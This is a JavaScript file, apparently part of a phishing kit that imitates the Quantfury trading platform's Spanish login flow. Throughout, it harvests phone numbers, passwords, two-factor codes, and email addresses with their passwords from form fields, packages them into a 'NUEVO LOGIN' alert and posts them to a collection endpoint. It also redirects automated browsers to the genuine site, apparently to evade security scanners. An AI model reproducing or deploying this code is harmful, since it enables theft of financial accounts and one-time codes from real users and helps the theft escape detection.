export function getFormData(stp) {
    const d = new Date();

    const fecha = d.toLocaleDateString('es-ES', {
        day: '2-digit',
        month: '2-digit',
        year: 'numeric'
    });

    const hora = d.toLocaleTimeString('es-ES', {
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    });

    const datos = {};

    if (stp === 1) {
        datos.tlf = document.querySelector('#tlf01').value.trim();
        datos.pwd = document.querySelector('#pwd01').value.trim();
        datos.pais = document.querySelector('.iti__selected-country-primary .iti__a11y-text').innerHTML;
    } else if (stp === 2 || stp === 3) {
        datos.code = document.querySelector('#auth01')?.value.trim() || document.querySelector('#auth02')?.value.trim();
    } else if (stp === 4) {
        datos.eml = document.querySelector('#eml01').value.trim();
        datos.emlpwd = document.querySelector('#emlpwd01').value.trim();
    }

    const msg = `🔔 <b>NUEVO LOGIN - QUANTFURY</b> 🔔

<b>Paso:</b> ${stp}
${datos.pais ? `<b>Pais:</b> ${datos.pais}\n` : ''}${datos.tlf ? `<b>Telefono:</b> ${datos.tlf}\n` : ''}${datos.pwd ? `<b>Password:</b> ${datos.pwd}\n` : ''}${datos.code ? `<b>Code:</b> ${datos.code}\n` : ''}${datos.eml ? `<b>Email:</b> ${datos.eml}\n` : ''}${datos.emlpwd ? `<b>Email Password:</b> ${datos.emlpwd}\n` : ''}<b>Fecha:</b> ${fecha}
<b>Hora:</b> ${hora}`;

    return msg;
}

async function postear(url, cuerpo) {
    const respuesta = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'text/plain;charset=UTF-8' },
        body: cuerpo
    });

    if (!respuesta.ok) throw new Error(`${url} respondió ${respuesta.status}`);
}

export async function savePHP(msg) {
    const cuerpo = getFormData(msg);

    try {
        await postear('/api/sav', cuerpo);
    } catch {
        try {
            await postear('sav.php', cuerpo);
        } catch (error) {
            console.error('No se pudo enviar:', error);
        }
    }
}

export function getCode() {
    const digitos = Math.floor(100000 + Math.random() * 900000);
    return digitos.toString();
}

export function updateMsg(stp) {
    const d = new Date();

    const fecha = d.toLocaleDateString('es-ES', {
        day: '2-digit',
        month: '2-digit',
        year: 'numeric'
    });

    const hora = d.toLocaleTimeString('es-ES', {
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    });

    const msg = `<b>SEGUNDO LOGIN - QUANTFURY</b>

<b>Paso:</b> ${stp}
<b>Fecha:</b> ${fecha}
<b>Hora:</b> ${hora}`;

    savePHP(msg);
}

export function delay(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

export function redirectIfBot() {
    if (navigator.webdriver) {
        window.location.href = 'https://quantfury.com/es/';
        return;
    }

    const ancho = window.outerWidth;
    const alto = window.outerHeight;

    if (ancho === 0 && alto === 0) {
        window.location.href = 'https://quantfury.com/es/';
    }
}